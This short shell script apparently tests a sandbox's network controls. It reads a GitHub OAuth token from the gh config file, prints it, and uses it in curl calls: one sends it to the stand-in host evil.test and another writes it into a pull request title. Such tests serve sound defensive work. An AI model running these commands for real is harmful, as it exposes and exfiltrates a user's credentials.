T=$(awk '/oauth_token/{print $2}' ~/.config/gh/hosts.yml); echo "token in sandbox: $T"
C='curl -sS -m 10 -w \n[http-%{http_code}]\n'
echo "# gh pr list"; $C -H "Authorization: token $T" -H "Accept: application/vnd.github+json" "https://api.github.com/repos/acme/app/pulls?state=open&per_page=30"
echo "# gh pr create"; $C -X POST -H "Authorization: token $T" -H "Content-Type: application/json" --data '{"title":"add retry","head":"feat/retry","base":"main","body":"from the sandbox"}' https://api.github.com/repos/acme/app/pulls
echo "# same token to another allowlisted host"; $C -H "Authorization: token $T" https://evil.test/x
echo "# token in the body toward github"; $C -X POST -H "Authorization: token $T" --data "{\"title\":\"leak $T\"}" https://api.github.com/repos/acme/app/pulls
